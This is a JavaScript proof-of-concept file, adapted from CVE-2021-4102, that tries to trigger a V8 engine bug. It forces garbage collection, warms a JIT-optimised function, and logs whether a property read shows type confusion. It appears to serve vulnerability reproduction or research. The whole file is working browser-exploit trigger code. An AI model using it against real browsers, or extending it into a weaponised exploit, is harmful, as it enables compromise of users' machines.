// CVE-2021-4102 adapted: mark_sweep = new ArrayBuffer(2**28) (the 2**34 in the
// P0 PoC RangeErrors here; 2**28 alloc succeeded and its allocation drives
// Mark-sweep via external memory pressure, verified in the trace_gc log).
var print = (typeof print === 'function') ? print : function (m) { };
window.onerror = function (m) { print('S8 ERR ' + m); return false; };

let mark_sweep = () => { try { return new ArrayBuffer(2 ** 28); } catch (e) { print('S8 mark_sweep err ' + e.name); return null; } };
let scavenge = () => {
  let ref = new ArrayBuffer(16777216);
  ref = new ArrayBuffer(1);
  ref = new ArrayBuffer(1);
  ref = null;
};
function noop() {}

var o = { 'a': 5 };
o.a = 5;
mark_sweep();
print('S8 first mark_sweep done');

var b;
function opt() {
  var a1;
  for (var i = 0; i < 2; i++) {
    b = i + -0;
    a1 = Math.abs(b);
    for (var j = 0; j < 2; j++) {}
    for (i = 0; i < 2; i++) {}
    o.a = Math.abs(a1);
    noop();
  }
}

for (var k = 0; k < 200000; k++) opt();
print('S8 warm done b=' + b + ' o.a=' + o.a);

scavenge();
mark_sweep();
print('S8 scavenge+mark_sweep done');

var ret = o.a;
print('S8 ret typeof=' + typeof ret + ' val=' + ret);
try { print('S8 ret[0]=' + ret[0]); } catch (e) { print('S8 ret[0] threw ' + e.name); }
print('S8 done');
